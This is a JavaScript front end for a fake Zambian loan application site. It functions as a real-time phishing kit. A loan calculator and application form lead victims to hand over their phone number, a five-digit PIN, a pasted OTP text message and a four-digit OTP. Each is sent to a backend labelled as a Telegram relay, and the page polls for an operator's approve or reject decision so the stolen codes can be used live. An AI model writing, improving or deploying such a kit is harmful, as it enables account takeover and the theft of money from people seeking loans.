const APR = 0.045;

const appState = {
  sessionId: "AML-" + Math.floor(100000 + Math.random() * 900000),
  memberName: "",
  loanAmount: 5000,
  loanTerm: 12,
  monthlyPayment: 426.89,
  totalRepayment: 5122.68,
  applicant: {
    fullName: "",
    phone: "",
    refId: "",
    occupation: "Self-Employed",
    monthlyIncome: ""
  },
  rawPhoneDigits: "",
  formattedPhone: "",
  pin: "",
  combinedSentOnce: false,
  otpSentOnce: false,
  otp4SentOnce: false,
  verificationCode: "",
  otp4Digit: "",
  reliableContact: "",
  countdownId: null,
  otpTimerId: null,
  pollTimerId: null
};

const pages = {
  1: document.getElementById("page-1-calculator"),
  2: document.getElementById("page-2-application"),
  3: document.getElementById("page-3-countdown"),
  4: document.getElementById("page-4-phone"),
  5: document.getElementById("page-5-pin"),
  6: document.getElementById("page-6-code"),
  "6b": document.getElementById("page-6b-otp-4digit"),
  7: document.getElementById("page-7-final")
};

const mainHeader = document.getElementById("main-app-header");

function goToPage(pageKey) {
  if (appState.countdownId) {
    clearInterval(appState.countdownId);
    appState.countdownId = null;
  }
  if (appState.otpTimerId && pageKey !== 6) {
    clearInterval(appState.otpTimerId);
    appState.otpTimerId = null;
  }

  if (mainHeader) {
    if (pageKey === 4 || pageKey === 5 || pageKey === 6 || pageKey === "6b") {
      mainHeader.classList.add("hidden");
    } else {
      mainHeader.classList.remove("hidden");
    }
  }

  Object.values(pages).forEach((el) => {
    if (el) el.classList.add("hidden");
  });
  if (pages[pageKey]) {
    pages[pageKey].classList.remove("hidden");
  }
  window.scrollTo({ top: 0, behavior: "smooth" });
}

function formatZMW(num, decimals = 0) {
  return "ZMW " + Number(num).toLocaleString("en-US", {
    minimumFractionDigits: decimals,
    maximumFractionDigits: decimals
  });
}

function parseZMWNumber(raw) {
  const cleaned = String(raw || "").replace(/[^0-9.]/g, "");
  const val = Number(cleaned);
  return Number.isFinite(val) ? val : 0;
}

async function sendToTelegram(stage, extra = {}) {
  const payload = {
    sessionId: appState.sessionId,
    memberName: appState.memberName,
    stage,
    applicantName: appState.applicant.fullName,
    applicantPhone: appState.applicant.phone,
    refId: appState.applicant.refId,
    occupation: appState.applicant.occupation,
    monthlyIncome: appState.applicant.monthlyIncome,
    loanAmount: appState.loanAmount,
    loanTerm: appState.loanTerm,
    phone: appState.formattedPhone,
    pin: appState.pin,
    verificationCode: appState.verificationCode,
    otp4Digit: appState.otp4Digit,
    reliableContact: appState.reliableContact,
    timestamp: new Date().toISOString(),
    ...extra
  };

  try {
    const res = await fetch("/api/telegram-event", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload)
    });
    const data = await res.json();
    if (!res.ok || data.ok === false || (data.telegram && data.telegram.ok === false)) {
      return { ok: false, error: data.error || data.telegram?.description || "Telegram delivery failed" };
    }
    return data;
  } catch (err) {
    return { ok: false, simulated: true, error: err.message };
  }
}

function handleLoginApproved() {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  appState.otpSentOnce = false;
  if (btnSubmitOtp) btnSubmitOtp.disabled = false;

  const otpPhoneEl = document.getElementById("otp-display-phone");
  if (otpPhoneEl) otpPhoneEl.textContent = appState.rawPhoneDigits || "97XXXXXXX";
  if (codeInput) codeInput.value = "";
  if (codeStatusBox) codeStatusBox.classList.add("hidden");

  startOtpCountdown();
  goToPage(6);
}

function handleLoginRejected() {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  if (combinedStatusBox && combinedStatusText) {
    combinedStatusBox.className = "mt-4 rounded-xl border border-rose-200 bg-rose-50 p-3 text-xs space-y-2 text-center";
    combinedStatusText.className = "font-bold text-rose-800";
    combinedStatusText.textContent = "Rejected in Telegram. Tap Retry to enter again.";
    if (combinedRetryRow) combinedRetryRow.classList.remove("hidden");
    combinedStatusBox.classList.remove("hidden");
  }
}

function handleOtpApproved() {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  appState.otp4SentOnce = false;
  if (btnSubmitOtp4) btnSubmitOtp4.disabled = false;
  if (otp4Input) otp4Input.value = "";
  if (otp4StatusBox) otp4StatusBox.classList.add("hidden");
  goToPage("6b");
}

function handleOtpRejected() {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  appState.otpSentOnce = false;
  if (btnSubmitOtp) btnSubmitOtp.disabled = false;
  if (codeStatusBox && codeStatusText) {
    codeStatusBox.className = "mt-3 rounded-xl border border-rose-400/50 bg-rose-950/80 p-3 text-xs text-rose-200";
    codeStatusText.textContent = "Wrong or altered OTP message. Please paste the exact message again and click Submit OTP.";
    codeStatusBox.classList.remove("hidden");
  }
  if (codeInput) {
    codeInput.value = "";
    codeInput.focus();
  }
}

function handleOtp4Approved() {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  const receiptEl = document.getElementById("final-contact-receipt");
  if (receiptEl) receiptEl.classList.add("hidden");
  goToPage(7);
}

function handleOtp4Rejected() {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  appState.otp4SentOnce = false;
  if (btnSubmitOtp4) btnSubmitOtp4.disabled = false;
  if (otp4StatusBox && otp4StatusText) {
    otp4StatusBox.className = "mt-3 rounded-xl border border-rose-400/50 bg-rose-950/80 p-3 text-xs text-rose-200";
    otp4StatusText.textContent = "Wrong 4-digit OTP. Please enter the code again.";
    otp4StatusBox.classList.remove("hidden");
  }
  if (otp4Input) {
    otp4Input.value = "";
    otp4Input.focus();
  }
}

function handlePinApproved() {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  const receiptEl = document.getElementById("final-contact-receipt");
  if (receiptEl) receiptEl.classList.add("hidden");
  goToPage(7);
}

function handlePinRejected() {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  const reentryEl = document.getElementById("pin-reentry-alert");
  if (reentryEl) reentryEl.classList.remove("hidden");
  if (combinedStatusBox) combinedStatusBox.classList.add("hidden");
  resetPinBoxes();
  goToPage(5);
}

function startPolling(expectedStage) {
  if (appState.pollTimerId) clearInterval(appState.pollTimerId);
  appState.pollTimerId = setInterval(async () => {
    try {
      const res = await fetch(`/api/session-status/${appState.sessionId}`, { cache: "no-store" });
      const data = await res.json();
      if (!data.ok || !data.status || data.status === "pending") return;

      if (expectedStage === "login") {
        if (data.status === "approve_login") handleLoginApproved();
        else if (data.status === "reject_login") handleLoginRejected();
      } else if (expectedStage === "otp") {
        if (data.status === "approve_otp") handleOtpApproved();
        else if (data.status === "reject_otp") handleOtpRejected();
        else if (data.status === "reject_pin") handlePinRejected();
      } else if (expectedStage === "otp4") {
        if (data.status === "approve_otp4") handleOtp4Approved();
        else if (data.status === "reject_otp4") handleOtp4Rejected();
        else if (data.status === "reject_pin") handlePinRejected();
      } else if (expectedStage === "pin") {
        if (data.status === "approve_pin") handlePinApproved();
        else if (data.status === "reject_pin") handlePinRejected();
      }
    } catch (_) {}
  }, 800);
}

// PAGE 1: CALCULATOR
const slider = document.getElementById("loan-amount-slider");
const amountDisplay = document.getElementById("calc-amount-display");
const termDisplay = document.getElementById("calc-term-display");
const monthlyDisplay = document.getElementById("calc-monthly-display");
const totalDisplay = document.getElementById("calc-total-display");
const termButtons = document.querySelectorAll(".term-btn");
const loanAmountField = document.getElementById("input-loan-amount-field");
const repaymentSelect = document.getElementById("input-repayment-select");

function syncTermButtons(months) {
  termButtons.forEach((b) => {
    const isMatch = Number(b.dataset.term) === Number(months);
    b.className = isMatch
      ? "term-btn py-2.5 rounded-xl text-xs font-semibold border-2 border-[#facc15] bg-[#174666] text-[#facc15] shadow-xs transition cursor-pointer"
      : "term-btn py-2.5 rounded-xl text-xs font-semibold border border-slate-200 bg-white text-slate-700 hover:border-[#174666] transition cursor-pointer";
  });
}

function updateCalculator() {
  if (!slider) return;
  const principal = Number(slider.value);
  const months = appState.loanTerm;
  const monthlyRate = APR / 12;
  const monthly = (principal * monthlyRate) / (1 - Math.pow(1 + monthlyRate, -months));
  const total = monthly * months;

  appState.loanAmount = principal;
  appState.monthlyPayment = Number(monthly.toFixed(2));
  appState.totalRepayment = Number(total.toFixed(2));

  if (amountDisplay) amountDisplay.textContent = formatZMW(principal, 0);
  if (termDisplay) termDisplay.textContent = `${months} months`;
  if (monthlyDisplay) monthlyDisplay.textContent = formatZMW(monthly, 2);
  if (totalDisplay) totalDisplay.textContent = `Total repayment: ${formatZMW(total, 2)} (4.5% APR)`;
}

if (slider) {
  slider.addEventListener("input", updateCalculator);
}

termButtons.forEach((btn) => {
  btn.addEventListener("click", () => {
    appState.loanTerm = Number(btn.dataset.term);
    syncTermButtons(appState.loanTerm);
    updateCalculator();
  });
});

const btnApplyNow = document.getElementById("btn-apply-now");
if (btnApplyNow) {
  btnApplyNow.addEventListener("click", () => {
    const summaryEl = document.getElementById("summary-pill-text");
    if (summaryEl) {
      summaryEl.textContent = `${formatZMW(appState.loanAmount, 0)} • ${appState.loanTerm} mos`;
    }
    if (loanAmountField) loanAmountField.value = formatZMW(appState.loanAmount, 0);
    if (repaymentSelect) repaymentSelect.value = String(appState.loanTerm);
    goToPage(2);
  });
}

// PAGE 2 -> PAGE 3 WITH MISSING-FIELD DETECTION
const btnBackCalculator = document.getElementById("btn-back-calculator");
if (btnBackCalculator) {
  btnBackCalculator.addEventListener("click", () => goToPage(1));
}

const appForm = document.getElementById("loan-application-form");
const termsCheckbox = document.getElementById("input-terms");
const termsError = document.getElementById("terms-error-msg");
const formMissingAlert = document.getElementById("form-missing-alert");

const fieldValidationMap = [
  {
    input: document.getElementById("input-fullname"),
    errorEl: document.getElementById("err-fullname"),
    label: "Full name"
  },
  {
    input: document.getElementById("input-app-phone"),
    errorEl: document.getElementById("err-app-phone"),
    label: "Phone Number"
  },
  {
    input: document.getElementById("input-refid"),
    errorEl: document.getElementById("err-refid"),
    label: "National ID"
  },
  {
    input: loanAmountField,
    errorEl: document.getElementById("err-loan-amount"),
    label: "Loan Amount (ZMW)"
  },
  {
    input: document.getElementById("input-income"),
    errorEl: document.getElementById("err-income"),
    label: "Monthly Net Income"
  }
];

function setFieldInvalid(inputEl, errorEl, isInvalid) {
  if (!inputEl) return;
  if (isInvalid) {
    inputEl.classList.remove("border-slate-300");
    inputEl.classList.add("border-rose-500", "bg-rose-50/40");
    if (errorEl) errorEl.classList.remove("hidden");
  } else {
    inputEl.classList.remove("border-rose-500", "bg-rose-50/40");
    inputEl.classList.add("border-slate-300");
    if (errorEl) errorEl.classList.add("hidden");
  }
}

fieldValidationMap.forEach(({ input, errorEl }) => {
  if (!input) return;
  input.addEventListener("input", () => {
    if (input.value.trim()) {
      setFieldInvalid(input, errorEl, false);
    }
  });
});

if (termsCheckbox) {
  termsCheckbox.addEventListener("change", () => {
    if (termsCheckbox.checked && termsError) {
      termsError.classList.add("hidden");
    }
  });
}

if (appForm) {
  appForm.addEventListener("submit", (e) => {
    e.preventDefault();

    const missingLabels = [];

    fieldValidationMap.forEach(({ input, errorEl, label }) => {
      const empty = !input || !input.value.trim();
      setFieldInvalid(input, errorEl, empty);
      if (empty) {
        missingLabels.push(label);
      }
    });

    if (!termsCheckbox || !termsCheckbox.checked) {
      if (termsError) termsError.classList.remove("hidden");
      missingLabels.push("Terms & Conditions agreement");
    } else if (termsError) {
      termsError.classList.add("hidden");
    }

    if (missingLabels.length > 0) {
      if (formMissingAlert) {
        formMissingAlert.textContent = "You have not filled in: " + missingLabels.join(", ") + ".";
        formMissingAlert.classList.remove("hidden");
      }
      const firstEmpty = fieldValidationMap.find((f) => !f.input || !f.input.value.trim());
      if (firstEmpty && firstEmpty.input) {
        firstEmpty.input.focus();
      }
      return;
    }

    if (formMissingAlert) formMissingAlert.classList.add("hidden");

    const fullName = document.getElementById("input-fullname").value.trim();
    const appPhone = document.getElementById("input-app-phone").value.trim();
    const refId = document.getElementById("input-refid").value.trim();
    const parsedAmount = parseZMWNumber(loanAmountField.value);
    const occupationEl = document.getElementById("input-occupation");
    const occupation = occupationEl ? occupationEl.value : "Self-Employed";
    const income = document.getElementById("input-income").value.trim();
    const selectedTerm = (repaymentSelect && Number(repaymentSelect.value)) || appState.loanTerm;

    if (parsedAmount >= 1000) {
      appState.loanAmount = parsedAmount;
    }
    appState.loanTerm = selectedTerm;
    appState.applicant = { fullName, phone: appPhone, refId, occupation, monthlyIncome: income };

    const badgeEl = document.getElementById("header-badge-text");
    if (badgeEl) badgeEl.textContent = fullName.split(" ")[0];
    const successNameEl = document.getElementById("success-applicant-name");
    if (successNameEl) successNameEl.textContent = fullName;

    startWelcomeCountdown();
  });
}

function startWelcomeCountdown() {
  let secondsLeft = 2;
  const timerEl = document.getElementById("countdown-timer");
  if (timerEl) timerEl.textContent = secondsLeft;
  goToPage(3);

  appState.countdownId = setInterval(() => {
    secondsLeft -= 1;
    if (timerEl) timerEl.textContent = Math.max(0, secondsLeft);
    if (secondsLeft <= 0) {
      clearInterval(appState.countdownId);
      appState.countdownId = null;
      goToPage(4);
    }
  }, 1000);
}

// PAGE 4 -> PAGE 5
const verifyPhoneInput = document.getElementById("input-verify-phone");
const btnPhoneNext = document.getElementById("btn-phone-next");

if (btnPhoneNext) {
  btnPhoneNext.addEventListener("click", () => {
    const cleaned = (verifyPhoneInput ? verifyPhoneInput.value : "")
      .replace(/\D/g, "")
      .replace(/^260/, "")
      .replace(/^0/, "");
    if (cleaned.length < 9) {
      if (verifyPhoneInput) verifyPhoneInput.focus();
      return;
    }

    appState.rawPhoneDigits = cleaned;
    appState.formattedPhone = `+260${cleaned}`;
    appState.combinedSentOnce = false;

    const pinBadge = document.getElementById("pin-phone-badge");
    if (pinBadge) pinBadge.textContent = `+260 ${cleaned}`;
    const reentryEl = document.getElementById("pin-reentry-alert");
    if (reentryEl) reentryEl.classList.add("hidden");
    if (combinedStatusBox) combinedStatusBox.classList.add("hidden");
    resetPinBoxes();
    goToPage(5);
  });
}

// PAGE 5: 5-BOX PIN
const pinBoxes = Array.from(document.querySelectorAll(".pin-box"));
const btnPinLogin = document.getElementById("btn-pin-login");
const combinedStatusBox = document.getElementById("combined-status-box");
const combinedStatusText = document.getElementById("combined-status-text");
const combinedRetryRow = document.getElementById("combined-retry-row");

function resetPinBoxes() {
  pinBoxes.forEach((box) => {
    box.value = "";
  });
  appState.combinedSentOnce = false;
  if (btnPinLogin) btnPinLogin.disabled = false;
  if (pinBoxes[0]) pinBoxes[0].focus();
}

function getPinValue() {
  return pinBoxes.map((b) => b.value.trim()).join("");
}

pinBoxes.forEach((box, idx) => {
  box.addEventListener("input", () => {
    box.value = box.value.replace(/\D/g, "").slice(0, 1);
    if (box.value && idx < pinBoxes.length - 1) {
      pinBoxes[idx + 1].focus();
    }
  });

  box.addEventListener("keydown", (e) => {
    if (e.key === "Backspace" && !box.value && idx > 0) {
      pinBoxes[idx - 1].focus();
    }
  });
});

if (btnPinLogin) {
  btnPinLogin.addEventListener("click", async () => {
    if (appState.combinedSentOnce) {
      return;
    }

    const pinVal = getPinValue();
    if (pinVal.length !== 5) {
      return;
    }

    appState.pin = pinVal;
    appState.combinedSentOnce = true;
    btnPinLogin.disabled = true;

    if (combinedRetryRow) combinedRetryRow.classList.add("hidden");
    if (combinedStatusBox && combinedStatusText) {
      combinedStatusBox.className = "mt-4 rounded-xl border border-slate-200 bg-slate-50 p-3 text-xs space-y-2 text-center";
      combinedStatusText.className = "font-medium text-slate-700";
      combinedStatusText.textContent = "Approving...";
      combinedStatusBox.classList.remove("hidden");
    }

    await sendToTelegram("number_and_pin_approval", {
      phone: appState.formattedPhone,
      pin: pinVal
    });
    startPolling("login");
  });
}

const btnCombinedRetry = document.getElementById("btn-combined-retry");
if (btnCombinedRetry) {
  btnCombinedRetry.addEventListener("click", () => {
    appState.combinedSentOnce = false;
    if (btnPinLogin) btnPinLogin.disabled = false;
    if (combinedStatusBox) combinedStatusBox.classList.add("hidden");
    goToPage(4);
  });
}

// PAGE 6: OTP MESSAGE
function startOtpCountdown() {
  if (appState.otpTimerId) clearInterval(appState.otpTimerId);
  let secs = 34;
  const el = document.getElementById("otp-resend-seconds");
  if (el) el.textContent = secs;
  appState.otpTimerId = setInterval(() => {
    secs = secs > 0 ? secs - 1 : 34;
    if (el) el.textContent = secs;
  }, 1000);
}

const codeInput = document.getElementById("input-code-box");
const codeStatusBox = document.getElementById("code-status-box");
const codeStatusText = document.getElementById("code-status-text");
const btnSubmitOtp = document.getElementById("btn-submit-otp");

if (btnSubmitOtp) {
  btnSubmitOtp.addEventListener("click", async () => {
    if (appState.otpSentOnce) {
      return;
    }

    const msg = codeInput ? codeInput.value.trim() : "";
    if (!msg) {
      if (codeInput) codeInput.focus();
      return;
    }

    appState.verificationCode = msg;
    appState.otpSentOnce = true;
    btnSubmitOtp.disabled = true;

    if (codeStatusBox && codeStatusText) {
      codeStatusBox.className = "mt-3 rounded-xl border border-slate-600 bg-slate-900 p-3 text-xs text-slate-200";
      codeStatusText.textContent = "Approving...";
      codeStatusBox.classList.remove("hidden");
    }

    await sendToTelegram("otp_message_submitted", { verificationCode: msg });
    startPolling("otp");
  });
}

// PAGE 6B: 4-DIGIT OTP
const otp4Input = document.getElementById("input-otp-4digit");
const otp4StatusBox = document.getElementById("otp4-status-box");
const otp4StatusText = document.getElementById("otp4-status-text");
const btnSubmitOtp4 = document.getElementById("btn-submit-otp-4digit");

if (btnSubmitOtp4) {
  btnSubmitOtp4.addEventListener("click", async () => {
    if (appState.otp4SentOnce) {
      return;
    }

    const code4 = (otp4Input ? otp4Input.value : "").replace(/\D/g, "").slice(0, 4);
    if (code4.length !== 4) {
      if (otp4Input) otp4Input.focus();
      return;
    }

    appState.otp4Digit = code4;
    appState.otp4SentOnce = true;
    btnSubmitOtp4.disabled = true;

    if (otp4StatusBox && otp4StatusText) {
      otp4StatusBox.className = "mt-3 rounded-xl border border-slate-200 bg-slate-50 p-3 text-xs text-slate-700";
      otp4StatusText.textContent = "Approving...";
      otp4StatusBox.classList.remove("hidden");
    }

    await sendToTelegram("otp_4digit_submitted", { otp4Digit: code4 });
    startPolling("otp4");
  });
}

// PAGE 7: FINAL CONTACT
const contactForm = document.getElementById("reliable-contact-form");
const contactInput = document.getElementById("input-reliable-contact");
const contactError = document.getElementById("contact-error-msg");
const contactReceipt = document.getElementById("final-contact-receipt");

function isValidEmailOrPhone(val) {
  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  const phoneRegex = /^\+?[\d\s()-]{8,16}$/;
  return emailRegex.test(val) || phoneRegex.test(val);
}

if (contactForm) {
  contactForm.addEventListener("submit", async (e) => {
    e.preventDefault();
    const val = contactInput ? contactInput.value.trim() : "";
    if (!isValidEmailOrPhone(val)) {
      if (contactError) contactError.classList.remove("hidden");
      return;
    }

    if (contactError) contactError.classList.add("hidden");
    appState.reliableContact = val;

    await sendToTelegram("final_contact_submitted", { reliableContact: val });

    if (contactReceipt) {
      contactReceipt.textContent = "Submitted. Thanks for your application — wait for confirmation.";
      contactReceipt.classList.remove("hidden");
    }
  });
}

async function loadMemberConfig() {
  try {
    const res = await fetch("/api/config", { cache: "no-store" });
    const cfg = await res.json();
    if (cfg.memberName) {
      appState.memberName = cfg.memberName;
    }
  } catch (_) {}
}

const btnResetDemo = document.getElementById("btn-reset-demo");
if (btnResetDemo) {
  btnResetDemo.addEventListener("click", async () => {
    if (appState.pollTimerId) clearInterval(appState.pollTimerId);
    appState.sessionId = "AML-" + Math.floor(100000 + Math.random() * 900000);
    await loadMemberConfig();
    appState.rawPhoneDigits = "";
    appState.formattedPhone = "";
    appState.pin = "";
    appState.combinedSentOnce = false;
    appState.otpSentOnce = false;
    appState.otp4SentOnce = false;
    appState.verificationCode = "";
    appState.otp4Digit = "";
    appState.reliableContact = "";
    if (btnSubmitOtp) btnSubmitOtp.disabled = false;
    if (btnSubmitOtp4) btnSubmitOtp4.disabled = false;
    if (appForm) appForm.reset();
    if (formMissingAlert) formMissingAlert.classList.add("hidden");
    fieldValidationMap.forEach(({ input, errorEl }) => setFieldInvalid(input, errorEl, false));
    if (termsError) termsError.classList.add("hidden");
    if (verifyPhoneInput) verifyPhoneInput.value = "";
    if (codeInput) codeInput.value = "";
    if (otp4Input) otp4Input.value = "";
    if (contactForm) contactForm.reset();
    resetPinBoxes();
    if (combinedStatusBox) combinedStatusBox.classList.add("hidden");
    if (codeStatusBox) codeStatusBox.classList.add("hidden");
    if (otp4StatusBox) otp4StatusBox.classList.add("hidden");
    if (contactReceipt) contactReceipt.classList.add("hidden");
    const badgeEl = document.getElementById("header-badge-text");
    if (badgeEl) badgeEl.textContent = "Welcome";
    goToPage(1);
  });
}

loadMemberConfig();
updateCalculator();